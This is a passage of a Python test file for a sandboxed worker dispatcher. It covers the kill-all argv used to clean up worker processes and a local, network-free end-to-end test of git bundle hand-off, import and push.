    """Argv tail must stay tied to KILL_ALL_ARGS so procps-ng never sees a bare -1."""
    kill_tail = ["/bin/kill", *workrun.KILL_ALL_ARGS]
    assert kill_tail == ["/bin/kill", "-KILL", "--", "-1"]
    probe_signal = "-0"
    probe_argv = ["/bin/kill", probe_signal, *workrun.KILL_ALL_ARGS[1:]]
    assert probe_argv == ["/bin/kill", "-0", "--", "-1"]


def test_kill_all_argv_probe_parses_on_real_kill_binary():
    """Real /bin/kill (procps-ng) must accept the same shape with signal 0 only."""
    kill_bin = Path("/bin/kill")
    if not kill_bin.is_file():
        pytest.skip("/bin/kill missing on this host")
    probe_argv = [str(kill_bin), "-0", *workrun.KILL_ALL_ARGS[1:]]
    proc = subprocess.run(probe_argv, capture_output=True, timeout=5, check=False)
    assert proc.returncode == 0, (proc.stderr or proc.stdout).decode("utf-8", "replace")


def test_dispatcher_stop_kills_worker_uid_processes(tmp_path, monkeypatch):
    # R4 fix 2: the kill needs the preflight PROVEN for that uid — here it
    # passes (the fictional user exists with a different uid), so stop kills.
    fake_worker_user(monkeypatch)
    launcher = UidLauncher()
    st = admitted_store(tmp_path)
    assert create(st, FakeGh())["ok"] is True
    dispatcher, _, _ = make_dispatcher(tmp_path, st=st, launcher=launcher)
    assert dispatcher.run_once() is True
    launcher.alive = "alive"
    dispatcher.start()
    dispatcher.stop(timeout=5.0)
    assert launcher.kill_calls == [4242]


def test_command_runner_passes_an_explicit_env():
    runner = workrun.CommandRunner()
    result = runner.run(["printenv", "HH_R3_MARKER"], timeout=10.0,
                        env={"HH_R3_MARKER": "yes", "PATH": os.environ["PATH"]})
    assert result["exit"] == 0 and result["stdout"].strip() == b"yes"


# --- a real end-to-end pass over local git (no network, no GitHub) ----------

def test_bundle_side_end_to_end_with_real_git(tmp_path, monkeypatch):
    """The whole hand-off with the REAL CommandRunner and the REAL git against
    a local bare origin (repo_url monkeypatched to it): prepare → worker
    clone+branch+bundle → hardened import → push — exactly the argv shapes
    the scripted tests pin, here executed by git itself."""
    import subprocess

    clean_env = {"HOME": str(tmp_path), "PATH": os.environ["PATH"],
                 "GIT_CONFIG_NOSYSTEM": "1", "GIT_CONFIG_GLOBAL": "/dev/null",
                 "LC_ALL": "C"}

    def git(*argv, cwd=None):
        return subprocess.run(["git", *argv], cwd=cwd, env=clean_env,
                              capture_output=True, check=True)

    # a local "origin" with one commit on main
    origin = tmp_path / "origin.git"
    git("init", "-q", "--bare", str(origin))
    seed = tmp_path / "seed"
    git("init", "-q", str(seed))
    (seed / "f.txt").write_text("one\n", encoding="utf-8")
    git("-c", "user.email=ci@demo.invalid", "-c", "user.name=ci",
        "add", "f.txt", cwd=str(seed))
    git("-c", "user.email=ci@demo.invalid", "-c", "user.name=ci",
        "commit", "-qm", "one", cwd=str(seed))
    git("branch", "-M", "main", cwd=str(seed))
    git("push", "-q", str(origin), "main:main", cwd=str(seed))
    monkeypatch.setattr(workrun, "repo_url", lambda repo: str(origin))
    fake_worker_user(monkeypatch, uid=os.getuid())

    side = workrun.BundleGitSide(runner=workrun.CommandRunner(), root=tmp_path / "workruns")
    worker = pwd.getpwuid(os.getuid()).pw_name
    side.reset_handoff(1, 1, worker_user=worker)
    handoff = Path(side.prepare("example/demo", 1, complaint_text=b"", worker_user=worker))
    assert handoff == tmp_path / "workruns" / "handoff" / "item-1"
    base = (handoff / "in" / "base.sha").read_text(encoding="utf-8").strip()
    assert len(base) == 40

    # the worker side (real git, no network): clone the base bundle, work,
    # leave the branch as out/1/work.bundle
    worker = tmp_path / "worker"
    git("clone", "-q", str(handoff / "in" / "base.bundle"), str(worker))
    git("checkout", "-q", "-b", "hh/work-1", cwd=str(worker))
    (worker / "f.txt").write_text("one\ntwo\n", encoding="utf-8")
    git("-c", "user.email=worker@demo.invalid", "-c", "user.name=worker",
        "add", "f.txt", cwd=str(worker))
    git("-c", "user.email=worker@demo.invalid", "-c", "user.name=worker",
        "commit", "-qm", "two", cwd=str(worker))
    # R4 fix 5: a THIN bundle from the recorded base (the prompt's shape) —
    # its prerequisite must equal the base SHA exactly
    git("bundle", "create", str(handoff / "out" / "1" / "work.bundle"),
        f"{base}..hh/work-1", cwd=str(worker))

    tip, detail = side.import_branch("example/demo", 1, "hh/work-1", worker_user="hh-worker", attempt=1)
    assert detail is None and isinstance(tip, str) and tip != base
    assert side.push("example/demo", 1, tip, "hh/work-1") is True
    # the branch landed on the origin EXACTLY at the validated tip
    landed = subprocess.run(["git", "-C", str(origin), "rev-parse", "refs/heads/hh/work-1"],
                            env=clean_env, capture_output=True, check=True)
    assert landed.stdout.decode().strip() == tip
    # a second import of the same bundle is idempotent (publish retries)
    tip2, detail2 = side.import_branch("example/demo", 1, "hh/work-1", worker_user="hh-worker", attempt=1)
    assert (tip2, detail2) == (tip, None)


# --- the turn cwd and prompt move to the hand-off dir -------------------------

